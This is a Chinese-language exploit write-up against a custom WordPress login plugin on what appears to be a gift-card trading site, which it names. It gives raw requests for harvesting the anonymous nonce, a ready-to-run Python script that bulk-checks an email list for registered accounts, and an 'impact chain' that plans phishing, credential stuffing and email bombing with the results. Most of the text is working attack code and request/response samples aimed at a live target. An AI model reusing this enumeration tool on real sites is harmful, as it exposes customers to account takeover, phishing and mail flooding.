## 漏洞面

WordPress 自研登录/注册插件（前端路由 /auth/，JS 变量 mgcsVars，AJAX 统一走 admin-ajax）存在两条 nopriv 动作：

| action（POST 参数） | 查询串 | 游客可用 | Turnstile |
|---|---|---|---|
| mgcs_ajax_magic_link_resend | ?mgcs_action=magic_link_resend | 是 | 无 |
| mgcs_ajax_verify_login | ?mgcs_action=verify_login | 是 | 无 |
| mgcs_ajax_email_exists | ?mgcs_action=email_exists | — | 拦截 |
| mgcs_ajax_magic_link | ?mgcs_action=magic_link | — | 拦截 |
| mgcs_ajax_reset_password | ?mgcs_action=reset_password | — | 拦截 |
| mgcs_ajax_register / mgcs_ajax_login | ?mgcs_action=register / login | — | 拦截 |

`magic_link_resend` 的业务逻辑是「如果这个邮箱有账号，就发验证码和登录链接；如果没有，就引导注册」，并且把分支结果以 JSON 字段返回给前端 —— 于是变成精确的存在性预言机。

## 原始请求

### 0. 取 nonce（匿名）

```
GET /auth/ HTTP/1.1
Host: TARGET
```

响应里 inline 脚本：

```js
var mgcsVars = {"nonce":"9f9b517599", ...};
```

该 nonce 对游客会话有效，可长期复用；换会话/长时间后失效，重新 grab 即可。

### 1. 未注册邮箱（阴性基线）

```
POST /wp-admin/admin-ajax.php?mgcs_action=magic_link_resend HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

action=mgcs_ajax_magic_link_resend&email=test%40example.com&type=login&security=9f9b517599
```

```json
{"success":true,"message":"Welcome to MyGiftCardSupply! Please create a new account.","register":true}
```

（当时该站注册邮箱池里没有 test@example.com，故走 register 分支；同一测试里 test@example.com 后来被注册后立刻变成 verify_login 分支 —— 说明判定的是真实账号表，不是关键词过滤。）

### 2. 已注册邮箱（阳性）

```
POST /wp-admin/admin-ajax.php?mgcs_action=magic_link_resend HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

action=mgcs_ajax_magic_link_resend&email=support%40example.com&type=login&security=9f9b517599
```

```json
{"success":true,"message":"A verification code and sign-in link were sent at {{date}} to <strong>support@example.com</strong>.","verify_login":true}
```

两条都 HTTP 200、都 success:true，唯一区分点就是 `verify_login` / `register` 字段与 message 文案。

## 批量脚本（python，含限速与重试）

```python
import re, sys, time, requests

BASE = sys.argv[1].rstrip('/')          # https://TARGET
LIST = sys.argv[2]                      # 一行一个邮箱
S = requests.Session()
S.trust_env = False                     # 有系统代理时先关掉，避免代理页污染判据
S.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'})

def get_nonce():
    h = S.get(BASE + '/auth/', timeout=20).text
    m = re.search(r'"nonce"\s*:\s*"([a-f0-9]{6,})"', h) or re.search(r'mgcsVars[^}]*"nonce"\s*:\s*"([a-f0-9]+)"', h)
    return m.group(1)

nonce = get_nonce()
print('nonce =', nonce)
url = BASE + '/wp-admin/admin-ajax.php?mgcs_action=magic_link_resend'

for e in (l.strip() for l in open(LIST) if l.strip()):
    try:
        r = S.post(url, data={
            'action': 'mgcs_ajax_magic_link_resend',
            'email': e, 'type': 'login', 'security': nonce
        }, timeout=20)
        t = r.text
        if '"verify_login":true' in t:
            print('EXISTS ', e)
        elif '"register":true' in t:
            print('absent ', e)
        else:
            print('UNKNOWN', e, r.status_code, t[:200])
            nonce = get_nonce()          # 大概率 nonce 失效，刷新后本条重跑
    except Exception as ex:
        print('ERR    ', e, ex)
    time.sleep(2)                        # 命中即真发信，别打快
```

## 影响链

1. **客户邮箱清单**：枚举出的已注册邮箱是后续定向钓鱼、凭据填充、社工的种子（该站为礼品卡交易站，账号内直接关联订单/卡密）。
2. **邮件触发面**：对任意已注册邮箱可反复调用，无验证码、无频率限制回显，形成邮件轰炸；配合 `type=login` 发出的「登录链接」是天然的高可信钓鱼诱饵（受害者会真的在等待这封邮件）。
3. **与其他链串联**：枚举结果可直接喂给站点弱口令/凭据填充（同家族 WordPress 站点常见自研内联登录与 xmlrpc 旁路），或与 reset-password 类通道交叉验证。

## 判据速记

- `"verify_login":true` → 邮箱已注册（且对端真的发了信）
- `"register":true` → 邮箱未注册
- 两者 HTTP 均为 200，别用状态码判
- 判据在 JSON 正文，用 `--data-urlencode` 而不是手拼，避免 @ 与 + 被截断